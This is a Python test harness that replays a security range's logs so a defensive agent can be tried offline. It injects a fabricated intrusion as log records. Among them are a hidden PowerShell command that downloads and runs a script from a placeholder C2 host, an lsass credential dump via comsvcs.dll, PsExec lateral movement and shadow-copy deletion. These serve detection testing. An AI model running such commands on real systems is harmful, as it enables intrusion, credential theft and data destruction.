"""A replay range for trying the agent offline. Standard library only.

The logs are REAL: a copy of a range's own records, saved by ``python -m fake_run.snapshot``
into fake_run/snapshot/ (baseline days plus the live day so far). ``FakeRange`` answers the
agent's read calls from that copy, with the same field names and the same paging limit as
the real API, and lets the live day arrive round by round.

The copied live day held no attack, so one is INJECTED here: a handful of records written
in the range's own layout, on real hosts, timed across the rounds. They carry a hidden
``_injected`` mark that the client strips; only the report reads it. The injected steps are
this file's invention and say nothing about how the contest's attacker behaves.

The replay does not react to the defender's actions, and it keeps no score.
"""
import datetime
import hashlib
import json
import pathlib

from starter_kit.client import RangeError

SNAPSHOT = pathlib.Path(__file__).parent / "snapshot"
ROUNDS = 8
PAGE_LIMIT = 2000                      # the real API refuses more
STAMP = "%Y-%m-%dT%H:%M:%SZ"

W32 = "C:\\Windows\\System32"
POWERSHELL = W32 + "\\WindowsPowerShell\\v1.0\\powershell.exe"
WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
SVCHOST, RUNDLL32, LSASS = W32 + "\\svchost.exe", W32 + "\\rundll32.exe", W32 + "\\lsass.exe"
PSEXESVC = "C:\\Windows\\PSEXESVC.exe"
C2 = ("cdn.office-telemetry.example", "203.0.113.45")          # documentation addresses
C2_SECOND = ("static.cdn-edge-cache.example", "198.51.100.77")
IMPLANT = "wupdmgr.exe -k netsvcs"


def parse(stamp):
    return datetime.datetime.strptime(stamp, STAMP)


class Recording:
    """The snapshot plus the injected attack, sorted by time."""

    def __init__(self, folder=SNAPSHOT, inject=True):
        if not (folder / "meta.json").exists():
            raise SystemExit("No snapshot in %s. Make one first:\n    python -m fake_run.snapshot <range url>" % folder)
        load = lambda name: json.loads((folder / name).read_text(encoding="utf-8"))
        self.meta = load("meta.json")
        self.hosts = load("hosts.json")
        self.host_details = load("host_details.json") if (folder / "host_details.json").exists() else {}
        self.records = {kind: load(kind + ".json") for kind in ("sysmon", "eventlog", "defender")}
        for kind in ("network", "dnsserver"):               # copied since the first_try detection reads them
            if (folder / (kind + ".json")).exists():
                self.records[kind] = load(kind + ".json")
        self.copied = sum(len(rows) for rows in self.records.values())
        self.live_start = parse(self.meta["live_day"] + "T00:00:00Z")
        self.live_end = parse(self.meta["newest_record"])
        self.step = (self.live_end - self.live_start) / ROUNDS
        self.by_name = {h["hostname"]: h for h in self.hosts}
        self.injected = []                      # (kind, record), for the report only
        self._next_id = 9000000
        self._pid = 20000
        if inject:
            self._attack()
        for rows in self.records.values():
            rows.sort(key=lambda r: (r["timestamp"], r["_id"]))

    def round_end(self, n):
        return self.live_end if n >= ROUNDS else self.live_start + self.step * n

    # -- writing injected records, in the range's own layout -------------------------------
    def _add(self, kind, round_no, part, host, **fields):
        when = self.live_start + self.step * (round_no - 1 + part)
        self._next_id += 1
        record = {"source": "security" if kind == "eventlog" else kind, "host": host, "timestamp": when.strftime(STAMP),
                  "channel": "Security" if kind == "eventlog" else "Microsoft-Windows-Sysmon/Operational"}
        record.update(fields)
        record["_id"] = self._next_id
        record["_injected"] = True
        self.records[kind].append(record)
        self.injected.append((kind, record))
        return record

    def _proc(self, round_no, part, host, user, image, command, parent):
        self._pid += 37
        self._add("sysmon", round_no, part, host, event_id=1, image=image, parent_image=parent, command_line=command,
                  user=user, process_id=self._pid, parent_process_id=self._pid - 11,
                  hashes={"SHA256": hashlib.sha256((image + command).encode("utf-8")).hexdigest()}, logon_id="0x3e7")
        return self._pid

    def _beacon(self, round_no, part, host, user, image, pid, channel):
        ip = self.by_name[host]["ip"]
        self._add("sysmon", round_no, part, host, event_id=22, image=image, query_name=channel[0],
                  query_results=channel[1], user=user, process_id=pid)
        self._add("sysmon", round_no, part + 0.01, host, event_id=3, image=image, process_id=pid, user=user,
                  protocol="tcp", source_ip=ip, source_port=50000 + pid % 9000, destination_ip=channel[1],
                  destination_port=443)

    def _hop(self, round_no, part, target, source_ip):
        """One sideways move with the administrator's password, the way this range's admins also work."""
        admin = "CORP\\Administrator"
        implant = "C:\\Windows\\Temp\\wupdmgr.exe"
        self._add("eventlog", round_no, part, target, event_id=4624, target_user=admin, logon_type=3,
                  ip_address=source_ip, logon_process="NtLmSsp", logon_id="0x51f2a")
        self._add("eventlog", round_no, part + 0.02, target, event_id=7045, service_name="PSEXESVC",
                  image_path=PSEXESVC, service_type="user mode service", start_type="demand start", subject_user=admin)
        pid = self._proc(round_no, part + 0.04, target, admin, implant, IMPLANT, PSEXESVC)
        self._add("eventlog", round_no, part + 0.06, target, event_id=4698, subject_user=admin,
                  task_name="\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan Retry",
                  command=implant + " -k netsvcs")
        self._beacon(round_no, part + 0.1, target, admin, implant, pid, C2)
        return pid

    def _attack(self):
        # The range gives its machines new names at every reset, so they are picked by id.
        name = {h["id"]: h["hostname"] for h in self.hosts}
        zero, server, second, third, dc = (name[i] for i in ("WKS02", "SRV-FILE", "WKS03", "WKS11", "DC01"))
        user = "CORP\\asmith"
        home = "C:\\Users\\asmith\\AppData\\Roaming\\Microsoft\\Windows\\wupdmgr.exe"
        zero_ip = self.by_name[zero]["ip"]
        # Round 2: a document starts PowerShell, which fetches and runs a script.
        pid = self._proc(2, 0.30, zero, user, POWERSHELL,
                         "powershell -NoLogo -NoProfile -WindowStyle Hidden -Command \"IEX (New-Object "
                         "Net.WebClient).DownloadString('https://%s/u/a.ps1')\"" % C2[0], WINWORD)
        self._beacon(2, 0.32, zero, user, POWERSHELL, pid, C2)
        # Round 3: it installs itself under a name close to a real Windows task.
        self._add("eventlog", 3, 0.20, zero, event_id=4698, subject_user=user, command=home + " -k netsvcs",
                  task_name="\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan Retry")
        pid = self._proc(3, 0.25, zero, user, home, IMPLANT, SVCHOST)
        self._beacon(3, 0.30, zero, user, home, pid, C2)
        # Round 4: it dumps credentials with a Windows tool this range's baseline also shows near lsass.
        self._proc(4, 0.30, zero, user, RUNDLL32,
                   "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 "
                   "C:\\Users\\asmith\\AppData\\Local\\Temp\\wer.dmp full", home)
        self._add("sysmon", 4, 0.31, zero, event_id=10, source_image=RUNDLL32, target_image=LSASS,
                  granted_access="0x1438", user=user, source_process_id=self._pid)
        # Rounds 5-6: it moves sideways as the administrator.
        server_pid = self._hop(5, 0.20, server, zero_ip)
        self._hop(5, 0.45, second, zero_ip)
        self._hop(6, 0.20, third, zero_ip)
        self._add("eventlog", 6, 0.60, dc, event_id=4624, target_user="CORP\\Administrator", logon_type=3,
                  ip_address=self.by_name[server]["ip"], logon_process="NtLmSsp", logon_id="0x7a310")
        self._add("eventlog", 6, 0.62, dc, event_id=7045, service_name="PSEXESVC", image_path=PSEXESVC,
                  service_type="user mode service", start_type="demand start", subject_user="CORP\\Administrator")
        # Round 7: a second channel.
        self._beacon(7, 0.40, server, "CORP\\Administrator", "C:\\Windows\\Temp\\wupdmgr.exe", server_pid, C2_SECOND)
        # Round 8: it deletes the backups Windows keeps, the usual step before encrypting.
        for part, host in ((0.20, server), (0.35, second), (0.50, third)):
            self._proc(8, part, host, "CORP\\Administrator", W32 + "\\vssadmin.exe",
                       "vssadmin.exe delete shadows /all /quiet", "C:\\Windows\\Temp\\wupdmgr.exe")


def _public(record):
    return {k: v for k, v in record.items() if k != "_injected"}


class FakeRange:
    """Answers the calls the agent makes on ``RangeClient``, from the recording."""

    def __init__(self, recording=None):
        self.rec = recording or Recording()
        self.round = 0
        self.now = self.rec.live_start.strftime(STAMP)     # records after this moment do not exist yet
        self.queries = []                                  # one entry per read
        self.actions = []                                  # every action that reached the range
        self.ai_usage = None
        self._text = {}                                    # record id -> its text, for `contains`

    def _text_of(self, record):
        text = self._text.get(record["_id"])
        if text is None:
            text = self._text[record["_id"]] = json.dumps(_public(record)).lower()
        return text

    def next_round(self):
        self.round += 1
        self.now = self.rec.round_end(self.round).strftime(STAMP)
        return self.round

    def _asked(self, what, returned):
        self.queries.append({"round": self.round, "what": what, "records": returned})

    # -- looking -----------------------------------------------------------------------
    def hosts(self):
        self._asked("hosts", 0)
        return [dict(h) for h in self.rec.hosts]

    def host(self, host):
        if host not in self.rec.host_details:
            raise RangeError("GET /host/%s -> not in the snapshot (host details were not copied)" % host)
        self._asked("host %s" % host, 0)
        return json.loads(json.dumps(self.rec.host_details[host]))

    def stats(self, **_filters):
        by_day = {}
        for rows in self.rec.records.values():
            for r in rows:
                if r["timestamp"] <= self.now:
                    by_day[r["timestamp"][:10]] = by_day.get(r["timestamp"][:10], 0) + 1
        by_day.setdefault(self.rec.meta["live_day"], 0)      # the live day is listed from its first second
        self._asked("stats", 0)
        return {"total": sum(by_day.values()), "by_day": by_day}

    def logs(self, kind, host=None, event_id=None, since=None, until=None, contains=None, limit=100, offset=0,
             count_only=False, group_by=None, **_ignored):
        if limit > PAGE_LIMIT:
            raise RangeError("GET /logs/%s -> HTTP 422: limit should be less than or equal to %d" % (kind, PAGE_LIMIT))
        rows = [r for r in self.rec.records.get(kind, ())
                if r["timestamp"] <= self.now and (since is None or r["timestamp"] >= since)
                and (until is None or r["timestamp"] < until) and (host is None or r["host"] == host)
                and (event_id is None or r.get("event_id") == event_id)
                and (contains is None or contains.lower() in self._text_of(r))]
        page = [] if count_only else [_public(r) for r in rows[offset:offset + limit]]
        more = offset + len(page) < len(rows) and not count_only
        self._asked("logs %s%s" % (kind, "" if event_id is None else " event %s" % event_id), len(page))
        answer = {"count": len(rows), "returned": len(page), "offset": offset,
                  "next_offset": offset + len(page) if more else None, "results": page}
        if group_by:                    # how many matching records carry each value of that field
            groups = {}
            for r in rows:
                groups[str(r.get(group_by))] = groups.get(str(r.get(group_by)), 0) + 1
            answer["groups"] = groups
        return answer

    def logs_latest(self, kind, n=200, **filters):
        total = self.logs(kind, count_only=True, **filters)["count"]
        return self.logs(kind, offset=max(0, total - n), limit=n, **filters)

    def score(self):
        return {"live_score": 0, "max_live_score": 0, "availability_now": 1.0}

    def scorecard(self):
        if self.round < ROUNDS:
            raise RangeError("GET /sim/scorecard -> HTTP 409: run still live")
        return {"score_v2": None, "outcome": "replay ended (the replay keeps no score)"}

    def report_ai_usage(self, model, input_tokens, output_tokens, calls=0):
        self.ai_usage = {"model": model, "input_tokens": input_tokens, "output_tokens": output_tokens, "calls": calls}
        return {}

    # -- acting ------------------------------------------------------------------------
    def _act(self, name, **args):
        self.actions.append({"round": self.round, "at": self.now, "action": name, "args": args})
        return {"ok": True}

    def block_ioc(self, ioc): return self._act("block_ioc", ioc=ioc)
    def sinkhole(self, domain): return self._act("sinkhole", domain=domain)
    def kill_process(self, host, pid): return self._act("kill_process", host=host, pid=pid)
    def remove_persistence(self, host, artifact_id): return self._act("remove_persistence", host=host, artifact_id=artifact_id)
    def reset_credentials(self, user): return self._act("reset_credentials", user=user)
    def disable_account(self, user): return self._act("disable_account", user=user)
    def isolate(self, host): return self._act("isolate", host=host)
    def unisolate(self, host): return self._act("unisolate", host=host)
    def shutdown_all(self): return self._act("shutdown_all")
    def declare(self, **kw): return self._act("declare", **kw)
